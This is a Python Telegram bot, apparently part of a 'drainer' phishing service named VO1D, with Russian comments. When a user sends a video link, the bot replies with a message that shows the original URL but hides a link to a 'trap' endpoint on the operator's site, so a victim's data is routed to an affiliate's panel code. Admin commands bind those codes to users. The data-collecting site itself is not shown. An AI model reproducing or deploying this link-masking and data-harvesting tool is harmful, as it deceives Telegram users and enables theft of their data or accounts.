# language: Python, file: bot.py
import os
import time
import asyncio
import urllib.parse
from telethon import TelegramClient, events, Button
from telethon.tl.types import MessageEntityTextUrl
from telethon.errors import FloodWaitError
import db

API_ID = int(os.environ.get("API_ID", "0"))
API_HASH = os.environ.get("API_HASH", "")
BOT_TOKEN = os.environ.get("BOT_TOKEN", "")
ADMIN_ID = int(os.environ.get("ADMIN_ID", "6658790377"))
SITE_URL = os.environ.get("SITE_URL", "https://vo1d-production.up.railway.app")

# Инициализация клиента без вызова .start() прямо тут
bot = TelegramClient("vo1d_bot", API_ID, API_HASH)

def admin_only(fn):
    async def wrapper(e):
        if e.sender_id != ADMIN_ID:
            return
        return await fn(e)
    return wrapper

@bot.on(events.NewMessage(pattern=r"/start"))
async def start_handler(e):
    await e.reply("Бот запущен. Отправь ссылку на видео, чтобы получить дрейнер-ссылку.")

@bot.on(events.NewMessage(pattern=r"https?://\S+"))
async def on_link(e):
    url = e.raw_text.strip()
    uid = e.sender_id
    
    try:
        code = await db.get_user_by_id(uid)
    except Exception:
        code = None
        
    if not code and uid != ADMIN_ID:
        return await e.reply("❌ У тебя нет активного кода. Обратись к админу.")
    if not code:
        code = "2802" # Дефолтный код админа
    
    base_url = SITE_URL.replace("https://", "").replace("http://", "")
    encoded_target = urllib.parse.quote(url, safe='')
    trap_url = f"https://{base_url}/ingest?target={encoded_target}&code={code}"
    
    # Отправляем ОДНО сообщение с маскированной ссылкой
    await bot.send_message(
        e.chat_id,
        message=f"{url}\n\n✅ Данные упадут в панель для кода `{code}`.",
        formatting_entities=[
            MessageEntityTextUrl(offset=0, length=len(url), url=trap_url)
        ],
        link_preview=True
    )

@bot.on(events.NewMessage(pattern=r"/sinc (\d{4}) (\d+)"))
@admin_only
async def sinc_handler(e):
    code = e.pattern_match.group(1)
    uid = int(e.pattern_match.group(2))
    
    try:
        await db.bind_code(code, uid)
        await e.reply(f"✅ Код `{code}` привязан к user_id `{uid}`. Теперь все его ссылки будут падать в панель с этим кодом.")
        try:
            await bot.send_message(uid, f"**Доступ активирован.**\nТвой код: {code}\nПанель: {SITE_URL}")
        except Exception:
            pass
    except Exception as ex:
        await e.reply(f"Ошибка базы: {ex}")

@bot.on(events.NewMessage(pattern=r"^/code$"))
@admin_only
async def code_handler(e):
    await e.reply("Отправь /sinc <code> <user_id> для привязки.")

async def main():
    # Инициализация базы
    try:
        await db.init()
    except Exception as ex:
        print(f"DB init error: {ex}")

    # Запуск с защитой от FloodWait
    while True:
        try:
            print("Подключаюсь к Telegram...")
            await bot.start(bot_token=BOT_TOKEN)
            print("VO1D bot up")
            await bot.run_until_disconnected()
        except FloodWaitError as e:
            print(f"⏳ FloodWait: Телеграм просит подождать {e.seconds} секунд. Ждем...")
            await asyncio.sleep(e.seconds + 10)
        except Exception as ex:
            print(f"Ошибка подключения: {ex}. Перезапуск через 10 секунд...")
            await asyncio.sleep(10)

if __name__ == "__main__":
    try:
        bot.loop.run_until_complete(main())
    except KeyboardInterrupt:
        print("Бот остановлен.")
